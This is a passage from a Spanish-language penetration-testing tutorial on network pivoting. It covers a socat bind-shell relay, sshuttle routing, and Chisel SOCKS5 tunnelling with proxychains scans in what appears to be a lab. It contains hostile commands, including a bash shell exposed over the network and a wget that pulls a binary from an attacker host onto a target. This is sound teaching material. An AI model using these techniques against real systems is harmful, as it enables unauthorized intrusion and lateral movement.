| `TCP4-LISTEN:9999` | Escucha conexiones entrantes en el puerto 9999      |
| `fork`             | Crea un proceso hijo por cada conexión        |
| `EXEC:/bin/bash`   | Ejecuta bash y lo conecta al canal de red |

---

**Paso 2 — Iniciamos el relay en el pivot**

El pivot queda escuchando en el puerto 8080 y reenvía todo el tráfico hacia la bind shell de la máquina interna en el puerto 9999.

`Target Machine`:

```bash
./socat TCP4-LISTEN:8080,fork TCP4:10.10.10.3:9999
```

|Parámetro|Descripción|
|---|---|
|`TCP4-LISTEN:8080`|Escucha conexiones entrantes del atacante|
|`fork`|Crea un proceso hijo por cada conexión|
|`TCP4:INTERNAL_MACHINE_IP:9999`|Reenvía el tráfico hacia la bind shell de la máquina interna|

---

**Paso 3 — Nos conectamos desde el atacante**

El atacante se conecta al pivot, el cual reenvía la conexión de forma transparente hacia la bind shell de la máquina interna, obteniendo acceso completo.

`Attacker Machine`:

```bash
rustcat -c 172.17.0.3 -p 8080
```

<img src="/budahacksecurity/uploads/md_images/pv/pv10.png" style="max-width:100%; border-radius:8px;">

---

### Sshuttle

Es una **"VPN transparente"** sobre SSH escrita en Python. A diferencia de proxychains (que requiere configurar cada herramienta), sshuttle enruta el tráfico a nivel del sistema operativo usando `iptables`, por lo que **cualquier herramienta funciona directamente** sin configuración adicional.


**Instalación**

Arch
```bash
sudo pacman -Sy sshuttle
```

Debian/Ubuntu
```bash
sudo apt-get update && apt install sshuttle
```

Fedora
```bash
sudo dnf install -y sshuttle
```



**Usando Sshuttle**

Para usar sshuttle como punto de pivot, usamos la flag `-r` para establecer una conexión remota con usuario y contraseña (igual que SSH), seguido de la **red interna** que queremos enrutar a través del host pivot:

```bash
sudo sshuttle -r pivot@172.18.0.2 10.10.10.0/24 -V
```

```bash
c : Starting firewall manager with command: ['/usr/bin/sshuttle', '-v', '--method', 'auto', '--firewall']
fw: Starting firewall with Python version 3.14.3
fw: ready method name nat.
c : Using default IPv4 listen address 127.0.0.1
c : IPv6 enabled: Using default IPv6 listen address ::1
c : Method: nat
c : IPv4: on
c : IPv6: on
c : UDP : off (not available with nat method)
c : DNS : off (available)
c : User: off (available)
c : Subnets to forward through remote host (type, IP, cidr mask width, startPort, endPort):
c :   (<AddressFamily.AF_INET: 2>, '10.10.10.0', 24, 0, 0)
c : Subnets to exclude from forwarding:
c :   (<AddressFamily.AF_INET: 2>, '127.0.0.1', 32, 0, 0)
c :   (<AddressFamily.AF_INET6: 10>, '::1', 128, 0, 0)
c : TCP redirector listening on ('::1', 12300, 0, 0).
c : TCP redirector listening on ('127.0.0.1', 12300).
c : Starting client with Python version 3.14.3
c : Connecting to server...
pivot@172.18.0.2's password:
 s: Running server on remote host with /usr/bin/python3 (version 3.12.3)
 s: latency setting = True
 s: auto-nets:False
c : Connected to server.
fw: setting up.
fw: ip6tables -w -t nat -N sshuttle-12300
fw: ip6tables -w -t nat -F sshuttle-12300
fw: ip6tables -w -t nat -I OUTPUT 1 -j sshuttle-12300
fw: ip6tables -w -t nat -I PREROUTING 1 -j sshuttle-12300
fw: ip6tables -w -t nat -A sshuttle-12300 -j RETURN --dest ::1/128 -p tcp
fw: ip6tables -w -t nat -A sshuttle-12300 -j RETURN -m addrtype --dst-type LOCAL
fw: iptables -w -t nat -N sshuttle-12300
fw: iptables -w -t nat -F sshuttle-12300
fw: iptables -w -t nat -I OUTPUT 1 -j sshuttle-12300
fw: iptables -w -t nat -I PREROUTING 1 -j sshuttle-12300
fw: iptables -w -t nat -A sshuttle-12300 -j RETURN --dest 127.0.0.1/32 -p tcp
fw: iptables -w -t nat -A sshuttle-12300 -j REDIRECT --dest 10.10.10.0/24 -p tcp --to-ports 12300
fw: iptables -w -t nat -A sshuttle-12300 -j RETURN -m addrtype --dst-type LOCAL
```

Observamos que **sshuttle** crea una regla en `iptables` para redirigir todo el tráfico hacia la red `10.10.10.0/24` a través del host pivot. Ahora podemos enumerar la red interna sin necesidad de configurar nada adicional.

```bash
sudo nmap -p22,80,3306 -sT -Pn -A 10.10.10.3 -vvv
```

```bash
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack
80/tcp open  http    syn-ack
```

Observamos que podemos acceder a la red interna como si estuviéramos en el mismo segmento de red, descubriendo que el host `10.10.10.3` tiene los puertos **22 (SSH)** y **80 (HTTP)** abiertos, todo sin necesidad de configurar `proxychains` ni ninguna otra herramienta adicional.

<img src="/budahacksecurity/uploads/md_images/pv/pv12.png" style="max-width:100%; border-radius:8px;">

---

### SOCKS5 Chisel

**Chisel** es una herramienta de tunneling de red basada en **TCP/UDP**, desarrollada en **Go**, que usa **HTTP** como canal de transporte para datos encapsulados y protegidos con **SSH**. Permite establecer conexiones **cliente-servidor**, facilitando la creación de túneles de red en entornos con **restricciones de firewall**.



**Flujo del Túnel**

```
Attacker                   Pivot (compromised)          Internal Network
   │                              │                          │
Firefox                           │                     10.183.0.3
127.0.0.1:1080  ──SOCKS5──>  chisel server             10.183.0.x
   │                          :1234 (HTTP)                   │
chisel client  <──────────────────┤                          │
   └──────────────────────────────┴──────────────────────────┘
                  TCP/UDP tunnel encrypted with SSH
```



**Obtener el Binario**

Descargamos el binario precompilado desde GitHub Releases eligiendo la arquitectura objetivo:

```
https://github.com/jpillora/chisel/releases
```



**Transferencia al Objetivo**

```bash
# Option 1: SCP
scp chisel pivot@172.17.0.2:/tmp

# Option 2: HTTP server from attacker
python3 -m http.server 8080

# On the target:
wget http://<attacker_ip>:8080/chisel -O /tmp/chisel
chmod +x /tmp/chisel
```



**Iniciar el Servidor en el Pivot**

El listener aceptará conexiones entrantes en el puerto **1234** con SOCKS5 y reenviará tráfico hacia todas las redes accesibles desde el host pivot:

```bash
root@e92851867a4d:/tmp# ./chisel server -v -p 1234 --socks5
2026/03/16 11:00:47 server: Fingerprint qPnZ5LXj3A04a0UDwf5ooB0M0D56rvRHC1c8Rugxni0=
2026/03/16 11:00:47 server: Listening on http://0.0.0.0:1234
```



**Iniciar el Cliente en el Atacante**

El cliente creará un túnel TCP/UDP sobre HTTP cifrado con SSH y escuchará en el puerto **1080**:

```bash
./chisel client -v 172.17.0.2:1234 socks
2026/03/16 11:03:42 client: Connecting to ws://172.17.0.2:1234
2026/03/16 11:03:42 client: tun: proxy#127.0.0.1:1080=>socks: Listening
2026/03/16 11:03:42 client: tun: Bound proxies
2026/03/16 11:03:42 client: Handshaking...
2026/03/16 11:03:42 client: Sending config
2026/03/16 11:03:42 client: Connected (Latency 442.009µs)
2026/03/16 11:03:42 client: tun: SSH connected
```

Verificamos que el túnel esté activo:

```bash
ss -tlnp | grep 1080
# LISTEN 0  128  127.0.0.1:1080  0.0.0.0:*  users:(("chisel",pid=XXXX,fd=X))
```



**Configurar Proxychains**

Editamos /etc/proxychains.conf y agregamos al final:

```
[ProxyList]
socks5 127.0.0.1 1080
```



**Escanear la Red Interna**

```bash
proxychains scapot -t 10.183.0.3 -m top -b
[proxychains] config file found: /etc/proxychains.conf
[proxychains] preloading /usr/lib/libproxychains4.so
[proxychains] DLL init: proxychains-ng 4.17

═══════════════════════════════════════════════════
 Scan completed | 2 open port(s)
═══════════════════════════════════════════════════
  ► 22     │ SSH    │ SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.15
  ► 80     │ HTTP   │ Apache/2.4.58 (Ubuntu)
═══════════════════════════════════════════════════
 Detected OS  │ Linux/Unix
═══════════════════════════════════════════════════
```



**Acceder al Servicio HTTP**

Tres opciones disponibles:

**Desde la terminal:**

```bash
proxychains firefox 10.183.0.3
```

**Desde FoxyProxy:**

<img src="/budahacksecurity/uploads/md_images/pv/pv13.png" style="max-width:100%; border-radius:8px;">

**Desde el Proxy nativo de Firefox:**

<img src="/budahacksecurity/uploads/md_images/pv/pv14.png" style="max-width:100%; border-radius:8px;">
